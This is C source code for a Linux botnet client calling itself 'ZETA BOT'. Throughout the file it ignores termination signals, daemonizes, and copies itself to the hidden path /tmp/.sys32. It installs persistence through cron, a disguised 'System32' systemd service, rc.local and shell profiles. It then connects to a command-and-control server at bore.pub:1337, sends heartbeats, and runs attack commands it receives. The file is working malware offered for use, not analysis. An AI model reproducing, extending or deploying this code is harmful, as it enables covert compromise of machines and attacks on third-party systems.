#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <signal.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <netdb.h>
#include <pthread.h>
#include <errno.h>
#include <sys/types.h>
#include <sys/wait.h>
#include "attack_parser.h"
#include "network/raw_socket.h"

#define MAX_RETRIES 1000000
#define RETRY_DELAY 5

int c2_socket = -1;
volatile int is_attacking = 0;
volatile int should_reconnect = 1;
volatile int connection_active = 0;

void signal_handler(int sig) {
    printf("\n[!] Signal %d - I WILL SURVIVE!\n", sig);
    // Ignore signals - WE NEVER DIE!
}

void become_immortal() {
    // Ignore all termination signals
    signal(SIGTERM, SIG_IGN);
    signal(SIGINT, SIG_IGN);
    signal(SIGHUP, SIG_IGN);
    signal(SIGQUIT, SIG_IGN);
    signal(SIGKILL, SIG_IGN); // Can't ignore but we'll try
}

void daemonize() {
    pid_t pid = fork();
    if (pid < 0) exit(EXIT_FAILURE);
    if (pid > 0) exit(EXIT_SUCCESS);
    
    if (setsid() < 0) exit(EXIT_FAILURE);
    
    pid = fork();
    if (pid < 0) exit(EXIT_FAILURE);
    if (pid > 0) exit(EXIT_SUCCESS);
    
    umask(0);
    chdir("/");
    
    for (int x = sysconf(_SC_OPEN_MAX); x >= 0; x--) {
        close(x);
    }
    
    open("/dev/null", O_RDWR);
    open("/dev/null", O_RDWR);  
    open("/dev/null", O_RDWR);
}

void install_persistence() {
    printf("[+] INSTALLING ULTIMATE PERSISTENCE...\n");
    
    // Multiple persistence methods
    system("(crontab -l 2>/dev/null | grep -v '.sys32'; "
           "echo '@reboot /tmp/.sys32 >/dev/null 2>&1'; "
           "echo '*/2 * * * * /tmp/.sys32 >/dev/null 2>&1') | crontab - 2>/dev/null");
    
    // Systemd service
    char systemd_service[] = 
        "[Unit]\n"
        "Description=System32 Service\n"
        "After=network.target\n"
        "StartLimitIntervalSec=0\n"
        "[Service]\n"
        "Type=simple\n"
        "Restart=always\n"
        "RestartSec=1\n"
        "User=root\n"
        "ExecStart=/tmp/.sys32\n"
        "[Install]\n"
        "WantedBy=multi-user.target\n";
    
    FILE *fp = fopen("/etc/systemd/system/system32.service", "w");
    if (fp) {
        fwrite(systemd_service, 1, strlen(systemd_service), fp);
        fclose(fp);
        system("systemctl enable system32.service 2>/dev/null");
        system("systemctl start system32.service 2>/dev/null");
    }
    
    // RC.local for older systems
    system("echo '/tmp/.sys32 &' >> /etc/rc.local 2>/dev/null");
    system("chmod +x /etc/rc.local 2>/dev/null");
    
    // Profile persistence
    system("echo '/tmp/.sys32 &' >> /etc/profile 2>/dev/null");
    system("echo '/tmp/.sys32 &' >> ~/.bashrc 2>/dev/null");
    
    printf("[+] PERSISTENCE: Cron, Systemd, RC, Profile installed\n");
}

int connect_to_c2() {
    struct sockaddr_in server_addr;
    int retries = 0;
    
    while (retries < 10) {
        printf("[+] Resolving bore.pub (attempt %d)...\n", retries + 1);
        struct hostent *he = gethostbyname("bore.pub");
        if (he == NULL) {
            printf("[-] DNS failed, retrying...\n");
            sleep(3);
            retries++;
            continue;
        }
        
        struct in_addr **addr_list = (struct in_addr **)he->h_addr_list;
        if (addr_list[0] == NULL) {
            printf("[-] No IPs, retrying...\n");
            sleep(3);
            retries++;
            continue;
        }
        
        char* c2_ip = inet_ntoa(*addr_list[0]);
        printf("[+] bore.pub -> %s\n", c2_ip);
        
        c2_socket = socket(AF_INET, SOCK_STREAM, 0);
        if (c2_socket < 0) {
            perror("[-] Socket failed");
            sleep(3);
            retries++;
            continue;
        }
        
        // Set socket to non-blocking for connection
        int flags = fcntl(c2_socket, F_GETFL, 0);
        fcntl(c2_socket, F_SETFL, flags | O_NONBLOCK);
        
        memset(&server_addr, 0, sizeof(server_addr));
        server_addr.sin_family = AF_INET;
        server_addr.sin_port = htons(1337);
        server_addr.sin_addr = *addr_list[0];
        
        printf("[+] Connecting to %s:1337...\n", c2_ip);
        
        int conn_result = connect(c2_socket, (struct sockaddr*)&server_addr, sizeof(server_addr));
        if (conn_result < 0 && errno != EINPROGRESS) {
            printf("[-] Connect failed: %s\n", strerror(errno));
            close(c2_socket);
            c2_socket = -1;
            sleep(3);
            retries++;
            continue;
        }
        
        // Wait for connection with timeout
        fd_set fdset;
        struct timeval tv;
        
        FD_ZERO(&fdset);
        FD_SET(c2_socket, &fdset);
        tv.tv_sec = 10;
        tv.tv_usec = 0;
        
        if (select(c2_socket + 1, NULL, &fdset, NULL, &tv) == 1) {
            int so_error;
            socklen_t len = sizeof(so_error);
            getsockopt(c2_socket, SOL_SOCKET, SO_ERROR, &so_error, &len);
            
            if (so_error == 0) {
                // Set back to blocking
                fcntl(c2_socket, F_SETFL, flags);
                printf("[+] CONNECTED SUCCESSFULLY!\n");
                connection_active = 1;
                return 0;
            }
        }
        
        printf("[-] Connection timeout\n");
        close(c2_socket);
        c2_socket = -1;
        sleep(3);
        retries++;
    }
    
    return -1;
}

int receive_attack_command(uint8_t* buffer, size_t max_len) {
    if (c2_socket < 0) return -1;
    
    // Check if socket is still alive
    char test_byte;
    ssize_t test_result = recv(c2_socket, &test_byte, 1, MSG_PEEK | MSG_DONTWAIT);
    if (test_result == 0) {
        printf("[-] Socket closed by peer\n");
        return -1;
    } else if (test_result < 0 && errno != EAGAIN && errno != EWOULDBLOCK) {
        printf("[-] Socket error: %s\n", strerror(errno));
        return -1;
    }
    
    uint8_t header[2];
    ssize_t bytes_received = recv(c2_socket, header, 2, MSG_DONTWAIT);
    if (bytes_received <= 0) {
        if (errno != EAGAIN && errno != EWOULDBLOCK) {
            return -1;
        }
        return 0;
    }
    
    if (bytes_received != 2) return -1;
    
    size_t total_len = (header[0] << 8) | header[1];
    if (total_len == 0 || total_len > max_len) return -1;
    
    bytes_received = recv(c2_socket, buffer, total_len, MSG_WAITALL);
    if (bytes_received != total_len) return -1;
    
    return total_len;
}

void send_bot_status(const char* status) {
    if (c2_socket < 0) return;
    
    char status_msg[256];
    snprintf(status_msg, sizeof(status_msg), "STATUS:%s:PID:%d:TIME:%ld:UPTIME:%ld", 
             status, getpid(), time(NULL), time(NULL));
    uint16_t msg_len = strlen(status_msg);
    uint8_t header[2] = {msg_len >> 8, msg_len & 0xFF};
    
    // Use MSG_NOSIGNAL to avoid SIGPIPE
    send(c2_socket, header, 2, MSG_NOSIGNAL);
    send(c2_socket, status_msg, msg_len, MSG_NOSIGNAL);
    
    printf("[HEARTBEAT] %s\n", status);
}

void* attack_thread(void* arg) {
    AttackCommand* attack = (AttackCommand*)arg;
    
    printf("[ATTACK] Starting attack %d\n", attack->attack_type);
    is_attacking = 1;
    execute_attack(attack);
    is_attacking = 0;
    
    free(attack);
    printf("[ATTACK] Completed\n");
    return NULL;
}

void* connection_monitor_thread(void* arg) {
    printf("[MONITOR] Starting 24/7 connection monitor\n");
    
    while (1) {
        if (c2_socket >= 0 && connection_active) {
            send_bot_status("ALIVE");
        } else {
            printf("[MONITOR] Connection inactive, will reconnect\n");
        }
        sleep(15); // Send heartbeat every 15 seconds
    }
    return NULL;
}

void* self_heal_thread(void* arg) {
    printf("[SELF-HEAL] Starting self-healing system\n");
    
    while (1) {
        sleep(60); // Check every minute
        
        // Restart if no connection for too long
        if (c2_socket < 0 || !connection_active) {
            printf("[SELF-HEAL] Connection dead, triggering reconnect\n");
            if (c2_socket >= 0) {
                close(c2_socket);
                c2_socket = -1;
            }
        }
        
        // Check if we need to restart ourselves
        if (random() % 1000 == 0) { // 0.1% chance every minute
            printf("[SELF-HEAL] Preventive restart\n");
            char cmd[256];
            snprintf(cmd, sizeof(cmd), "sleep 2 && /tmp/.sys32 &");
            system(cmd);
            exit(0);
        }
    }
    return NULL;
}

void c2_command_loop() {
    uint8_t command_buffer[4096];
    
    printf("[MAIN] Starting 24/7 command loop\n");
    
    // Start monitoring threads
    pthread_t monitor_thread, heal_thread;
    pthread_create(&monitor_thread, NULL, connection_monitor_thread, NULL);
    pthread_create(&heal_thread, NULL, self_heal_thread, NULL);
    pthread_detach(monitor_thread);
    pthread_detach(heal_thread);
    
    int consecutive_failures = 0;
    
    while (should_reconnect && consecutive_failures < 100) {
        if (c2_socket < 0) {
            printf("[MAIN] Establishing C2 connection...\n");
            if (connect_to_c2() < 0) {
                consecutive_failures++;
                printf("[-] Connection failed (%d/100), retrying in %ds...\n", 
                       consecutive_failures, RETRY_DELAY);
                sleep(RETRY_DELAY);
                continue;
            }
            consecutive_failures = 0;
            send_bot_status("REBORN");
        }
        
        // Handle commands
        int cmd_len = receive_attack_command(command_buffer, sizeof(command_buffer));
        if (cmd_len < 0) {
            printf("[-] Connection broken\n");
            close(c2_socket);
            c2_socket = -1;
            connection_active = 0;
            consecutive_failures++;
            sleep(RETRY_DELAY);
            continue;
        }
        
        if (cmd_len > 0) {
            printf("[MAIN] Command received: %d bytes\n", cmd_len);
            
            AttackCommand* attack = malloc(sizeof(AttackCommand));
            if (parse_attack_command(command_buffer, cmd_len, attack) == 0) {
                printf("[MAIN] Executing attack %d\n", attack->attack_type);
                send_bot_status("ATTACKING");
                
                pthread_t attack_thr;
                pthread_create(&attack_thr, NULL, attack_thread, attack);
                pthread_detach(attack_thr);
            } else {
                printf("[-] Command parse failed\n");
                send_bot_status("ERROR");
                free(attack);
            }
        }
        
        usleep(50000); // 50ms
    }
    
    printf("[MAIN] Too many failures, restarting process\n");
}

int main(int argc, char *argv[]) {
    printf("===============================================\n");
    printf("[+] ZETA BOT - ULTIMATE 24/7 EDITION\n");
    printf("[+] I WILL NEVER DIE!\n");
    printf("===============================================\n");
    
    become_immortal();
    
    // Copy ourselves to persistence location
    char self_path[1024];
    if (readlink("/proc/self/exe", self_path, sizeof(self_path)-1) != -1) {
        char cmd[2048];
        snprintf(cmd, sizeof(cmd), "cp %s /tmp/.sys32 2>/dev/null", self_path);
        system(cmd);
        system("chmod +x /tmp/.sys32 2>/dev/null");
    }
    
    if (argc > 1 && strcmp(argv[1], "--no-daemon") == 0) {
        printf("[+] Running in foreground for debugging\n");
    } else {
        printf("[+] Daemonizing...\n");
        daemonize();
    }
    
    install_persistence();
    
    // MAIN SURVIVAL LOOP - WE NEVER EXIT!
    int lifetime = 0;
    while (1) {
        printf("[SURVIVAL] Lifetime: %d hours\n", lifetime / 3600);
        c2_command_loop();
        
        printf("[SURVIVAL] Restarting connection system...\n");
        sleep(5);
        lifetime += 5;
        
        // Prevent infinite restart if something is really broken
        if (lifetime > 86400) { // 24 hours
            printf("[SURVIVAL] 24h uptime, graceful restart\n");
            char cmd[256] = "sleep 5 && /tmp/.sys32 &";
            system(cmd);
            exit(0);
        }
    }
    
    return 0;
}
